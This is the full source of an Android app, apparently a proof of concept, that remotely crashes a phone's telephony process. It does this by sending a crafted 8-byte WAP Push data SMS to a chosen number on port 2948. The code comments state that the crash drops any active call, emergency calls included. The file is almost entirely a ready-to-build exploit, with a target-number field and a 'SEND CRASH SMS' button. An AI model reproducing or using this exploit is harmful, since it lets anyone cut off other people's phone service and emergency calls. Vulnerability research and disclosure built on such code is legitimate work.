package com.markb.wappushcrash;

import android.Manifest;
import android.os.Build;
import android.app.Activity;
import android.content.Context;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.telephony.SmsManager;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.text.InputType;
import android.view.ViewGroup.LayoutParams;
import android.view.View;
import android.widget.AdapterView;
import android.widget.ArrayAdapter;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.Spinner;
import android.widget.TextView;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.List;
import java.util.Locale;

/**
 * WAP Push Remote Modem Crash
 *
 * Sends a crafted 8-byte WAP Push PDU to a target phone number on port 2948.
 * Triggers NegativeArraySizeException in WapPushOverSms.decodeWapPdu line 244
 * → uncaught in InboundSmsHandler.processMessagePart → kills com.android.phone
 * → CS_DEATH on any active call (including emergency).
 *
 * Auto-fills destination from active subscriptions when READ_PHONE_NUMBERS is
 * granted; user can override.
 */
public class MainActivity extends Activity {

    private static final byte[] CRASH_PDU = {
        0x01, 0x06, (byte) 0x88, (byte) 0x80, (byte) 0x80, (byte) 0x80, 0x00, (byte) 0xBE
    };

    private EditText phoneInput;
    private Spinner senderSpinner;
    private TextView status;
    private List<SubscriptionInfo> subs;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        // Android 15+ enforces edge-to-edge — system status bar is transparent and shows
        // the window background through it. Set window+root background to gray so the
        // status bar reads gray, making the signal-bar/no-service indicator obvious
        // when com.android.phone dies after the WAP Push.
        getWindow().getDecorView().setBackgroundColor(0xFFB0B0B0);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(0xFFB0B0B0);
        root.setPadding(48, 480, 48, 48);

        TextView destLabel = new TextView(this);
        destLabel.setText("Target phone number:");
        root.addView(destLabel);

        phoneInput = new EditText(this);
        phoneInput.setHint("e.g. 0401234567");
        phoneInput.setInputType(InputType.TYPE_CLASS_PHONE);
        root.addView(phoneInput);

        TextView senderLabel = new TextView(this);
        senderLabel.setText("Send from SIM:");
        senderLabel.setPadding(0, 24, 0, 0);
        root.addView(senderLabel);

        senderSpinner = new Spinner(this);
        root.addView(senderSpinner);

        Button sendBtn = new Button(this);
        sendBtn.setText("SEND CRASH SMS");
        sendBtn.setPadding(0, 32, 0, 32);
        sendBtn.setOnClickListener(v -> sendCrashSms());
        root.addView(sendBtn);

        status = new TextView(this);
        status.setPadding(0, 24, 0, 0);
        status.setTextSize(12);
        root.addView(status);

        ScrollView scroll = new ScrollView(this);
        scroll.addView(root, new LayoutParams(LayoutParams.MATCH_PARENT, LayoutParams.WRAP_CONTENT));
        setContentView(scroll);

        requestPermissions(new String[] {
            Manifest.permission.SEND_SMS,
            Manifest.permission.READ_PHONE_NUMBERS,
            Manifest.permission.READ_PHONE_STATE
        }, 1);

        populateSubsAndAutofill();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        populateSubsAndAutofill();
    }

    private void populateSubsAndAutofill() {
        try {
            SubscriptionManager sm = (SubscriptionManager)
                getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
            if (sm == null) return;

            if (checkSelfPermission(Manifest.permission.READ_PHONE_STATE) != PackageManager.PERMISSION_GRANTED) {
                status.setText("Grant READ_PHONE_STATE for SIM enumeration.");
                return;
            }

            subs = sm.getActiveSubscriptionInfoList();
            if (subs == null || subs.isEmpty()) {
                status.setText("No active SIMs found.");
                return;
            }

            String[] items = new String[subs.size()];
            for (int i = 0; i < subs.size(); i++) {
                SubscriptionInfo s = subs.get(i);
                items[i] = "subId " + s.getSubscriptionId()
                    + " — " + s.getDisplayName()
                    + " (slot " + s.getSimSlotIndex() + ")";
            }
            ArrayAdapter<String> adapter = new ArrayAdapter<>(this,
                android.R.layout.simple_spinner_item, items);
            adapter.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item);
            senderSpinner.setAdapter(adapter);

            senderSpinner.setOnItemSelectedListener(new AdapterView.OnItemSelectedListener() {
                @Override
                public void onItemSelected(AdapterView<?> parent, View view, int position, long id) {
                    autofillDestForSender(position);
                }
                @Override
                public void onNothingSelected(AdapterView<?> parent) {}
            });

            // Initial autofill for default-selected sender (position 0).
            autofillDestForSender(senderSpinner.getSelectedItemPosition());
        } catch (SecurityException e) {
            status.setText("SecurityException reading subscriptions: " + e.getMessage());
        } catch (Exception e) {
            status.setText("Auto-fill error: " + e.getMessage());
        }
    }

    /**
     * Set the destination input to the MSISDN of a SIM other than the selected sender.
     * Always overrides the input when the sender selection changes.
     */
    /**
     * Resolve the MSISDN for a subscription, trying every source available.
     * Empty for many eSIMs unless IMS-registered (numberFromIms). Order:
     *   1. SubscriptionManager.getPhoneNumber(subId)        — consolidated (API 33+)
     *   2. getPhoneNumber(subId, PHONE_NUMBER_SOURCE_IMS)   — eSIM-friendly
     *   3. getPhoneNumber(subId, PHONE_NUMBER_SOURCE_CARRIER)
     *   4. getPhoneNumber(subId, PHONE_NUMBER_SOURCE_UICC)
     *   5. SubscriptionInfo.getNumber()                     — legacy fallback
     */
    private String resolveNumber(SubscriptionInfo s) {
    if (s == null) return null;
    int subId = s.getSubscriptionId();

    
    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
        try {
            SubscriptionManager sm = getSystemService(SubscriptionManager.class);
            if (sm != null) {
                String n1 = sm.getPhoneNumber(subId);
                if (n1 != null && !n1.isEmpty()) return n1;
            }
        } catch (Throwable ignored) {}
    }


    try {
        String n = s.getNumber();
        if (n != null && !n.isEmpty()) return n;
    } catch (Throwable ignored) {}

    return null;
}

    private void autofillDestForSender(int senderPos) {
        if (subs == null || subs.isEmpty()) return;
        if (senderPos < 0 || senderPos >= subs.size()) senderPos = 0;
        String autoNum = null;
        int chosenIdx = -1;
        for (int i = 0; i < subs.size(); i++) {
            if (i == senderPos) continue;
            String n = resolveNumber(subs.get(i));
            if (n != null && !n.isEmpty()) {
                autoNum = n;
                chosenIdx = i;
                break;
            }
        }
        if (autoNum == null && !subs.isEmpty()) {
            String n = resolveNumber(subs.get(senderPos));
            if (n != null && !n.isEmpty()) {
                autoNum = n;
                chosenIdx = senderPos;
            }
        }
        if (autoNum != null) {
            phoneInput.setText(autoNum);
            status.setText("Auto-filled destination from SIM idx " + chosenIdx
                + " (subId " + subs.get(chosenIdx).getSubscriptionId() + "): " + autoNum);
        } else {
            status.setText("No MSISDN available on any SIM — enter manually.");
        }
    }

    private void sendCrashSms() {
        String dest = phoneInput.getText().toString().trim();
        if (dest.isEmpty()) {
            status.setText("Enter target phone number first.");
            return;
        }
        if (checkSelfPermission(Manifest.permission.SEND_SMS) != PackageManager.PERMISSION_GRANTED) {
            status.setText("SEND_SMS not granted.");
            return;
        }
        if (subs == null || subs.isEmpty()) {
            status.setText("No SIM info available — re-grant READ_PHONE_STATE.");
            return;
        }
        try {
            int pos = senderSpinner.getSelectedItemPosition();
            if (pos < 0 || pos >= subs.size()) pos = 0;
            int subId = subs.get(pos).getSubscriptionId();

            SmsManager mgr = getSystemService(SmsManager.class).createForSubscriptionId(subId);
            mgr.sendDataMessage(dest, null, (short) 2948, CRASH_PDU, null, null);

            String ts = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(new Date());
            status.setText(
                "[" + ts + "] SENT\n" +
                "  to: " + dest + "\n" +
                "  from: subId " + subId + " (slot " + subs.get(pos).getSimSlotIndex() + ")\n" +
                "  PDU: 01 06 88 80 80 80 00 BE (port 2948)\n\n" +
                "Watch logcat:\n" +
                "  adb logcat | grep -E 'NegativeArraySize|WapPushOverSms|com.android.phone'\n\n" +
                "Expected: FATAL EXCEPTION in com.android.phone within ~1-2s,\n" +
                "PID change for com.android.phone, signal-bar drop briefly."
            );
        } catch (SecurityException e) {
            status.setText("SecurityException on send: " + e.getMessage());
        } catch (Exception e) {
            status.setText("Send error: " + e.getMessage());
        }
    }
}
